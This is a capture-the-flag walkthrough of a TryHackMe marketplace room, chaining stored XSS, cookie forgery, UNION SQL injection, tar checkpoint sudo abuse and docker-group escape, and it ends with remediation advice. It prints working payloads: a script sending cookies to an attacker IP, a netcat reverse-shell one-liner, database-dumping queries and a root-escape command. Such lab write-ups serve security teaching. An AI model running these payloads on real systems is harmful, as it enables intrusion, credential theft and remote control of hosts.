# The Supermarket — TryHackMe (Medium)

**Techniques:** Stored XSS cookie theft, insecure deserialization (cookie
tampering to forge admin), SQL injection (UNION-based), sudo rule abuse via
`tar` checkpoint actions, Docker group privilege escalation

## Overview

A marketplace app running on two ports (nginx frontend, Node/Express API).
A stored XSS in listing creation steals an admin's cookie, which turns out
to be insecurely deserialized, letting the cookie be forged directly into
`admin:true` with no server-side validation. The admin panel then has a
SQL injection that dumps the full user table and private messages,
including a plaintext password reused over SSH. From there, a sudo rule on
a backup script is abused through `tar`'s checkpoint-action feature to pivot
to a second user, who belongs to the `docker` group, and mounting the host
filesystem into a container gives root.

## Recon

```bash
nmap -sC -sV -Pn 10.112.144.98
```

```
22/tcp    ssh    OpenSSH 7.6p1
80/tcp    http   nginx 1.19.2 — "The Marketplace"
32768/tcp http   Node.js (Express) — "The Marketplace"
```

Two separate web services for the same app: a static/nginx frontend and
a Node API behind it.

```bash
gobuster dir -u http://10.112.144.98 -w /usr/share/wordlists/dirb/big.txt
```

```
login, signup, messages (→ /login), robots.txt (disallows /admin)
```

## Stored XSS in Listings

Creating a new listing doesn't sanitize its input, and the content renders
unescaped wherever the listing is viewed:

![Stored XSS in a new listing](images/stored-xss-listing.png)

```html
<script>fetch('http://<attacker-ip>:9000/?cookie='+document.cookie)</script>
```

```bash
nc -lvnp 4444
```

Submitting the listing and waiting for an admin to view it exfiltrates
their session cookie:

![Listener catching the exfiltrated cookie](images/xss-listener-hit.png)

## Forging Admin via Cookie Deserialization

The captured cookie decodes to a serialized object:

![Deserialized cookie contents](images/cookie-deserialized.png)

```
admin:true
```

Since the app trusts this value client-side with no server-side check,
crafting a cookie with `admin:true` directly grants admin panel access:

![Admin panel access after cookie swap](images/admin-panel-access.png)

**Why this works:** storing an authorization flag in a cookie the client
controls, and deserializing it without any signature or server-side
verification, means any user can just declare themselves admin.

## First Flag

```
THM{[REDACTED]}
```

## SQL Injection in the Admin Panel

The admin panel's `user` parameter is injectable:

```
/admin?user=10 UNION SELECT 1,2,3,4
```

![Confirming column count with UNION](images/sqli-union-columns.png)

```
/admin?user=0 UNION SELECT 1,database(),3,4
```

```
/admin?user=0 UNION SELECT 1,group_concat(table_name),3,4
  FROM information_schema.tables WHERE table_schema='marketplace'
```

![Dumping table names](images/sqli-table-names.png)

```
/admin?user=0 UNION SELECT 1,group_concat(column_name),3,4
  FROM information_schema.columns WHERE table_name=0x7573657273
```

![Dumping column names for users](images/sqli-column-names.png)

```
/admin?user=0 UNION SELECT 1,group_concat(username,0x3a,password),3,4
  FROM users
```

![Dumping usernames and password hashes](images/sqli-users-dump.png)

Also worth checking: private messages between users, which can leak
further secrets:

```
/admin?user=0 UNION SELECT 1,group_concat(user_from,0x3a,user_to,0x3a,message_content),3,4
  FROM messages
```

![Dumping private messages](images/sqli-messages-dump.png)

One message leaks a plaintext password for user `jake` (id 3), reused for
SSH:

```bash
ssh jake@10.114.172.94
```

![SSH login as jake](images/ssh-login-jake.png)

## User Flag

```
THM{[REDACTED]}
```

## Privilege Escalation: Sudo + `tar` Checkpoint Abuse

```bash
sudo -l
```

```
User jake may run the following commands on the-marketplace:
    (michael) NOPASSWD: /opt/backups/backup.sh
```

`backup.sh` runs `tar` internally. GNU `tar` supports checkpoint actions
that can execute arbitrary commands during an archive operation, and if
the script runs `tar` inside a directory jake can write to, a crafted
file name abuses that feature directly instead of needing to read the
script itself.

```bash
msfvenom -p cmd/unix/reverse_netcat lhost=<attacker-ip> lport=1234 R
nc -lvnp 1234
```

```bash
echo 'mkfifo /tmp/ffuih; nc <attacker-ip> 1234 0</tmp/ffuih | /bin/sh >/tmp/ffuih 2>&1; rm /tmp/ffuih' > shell.sh
echo "" > "--checkpoint-action=exec=sh shell.sh"
echo "" > --checkpoint=1
```

```bash
sudo -u michael /opt/backups/backup.sh
```

This triggers `tar`'s checkpoint action as `michael`, landing a shell as
that user.

## Privilege Escalation: Docker Group to Root

```bash
id
```

```
uid=1002(michael) gid=1002(michael) groups=1002(michael),999(docker)
```

Being in the `docker` group is effectively root, since a container can
mount the entire host filesystem:

```bash
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

```bash
whoami
# root
cat /root/root.txt
```

```
THM{[REDACTED]}
```

## Fix It

- Sanitize and escape all user-supplied content before rendering it
  (stored XSS). Use a templating engine that auto-escapes by default.
- Never store an authorization decision (`admin:true`) in a client-side
  cookie without server-side signing/verification. Sessions should be
  opaque tokens validated against server state.
- Use parameterized queries everywhere; the admin panel's SQL injection
  came from directly concatenating user input into a query.
- Don't reuse passwords across different contexts (admin panel leak →
  SSH login here).
- Any sudo rule that runs `tar` (or other archivers) on attacker-reachable
  paths is exploitable via checkpoint actions. Pin exact arguments, avoid
  wildcards, and don't let the invoking user control the working directory.
- Membership in the `docker` group is root-equivalent. Treat it with the
  same care as sudo access, and don't add users to it unless they
  genuinely need full host control.
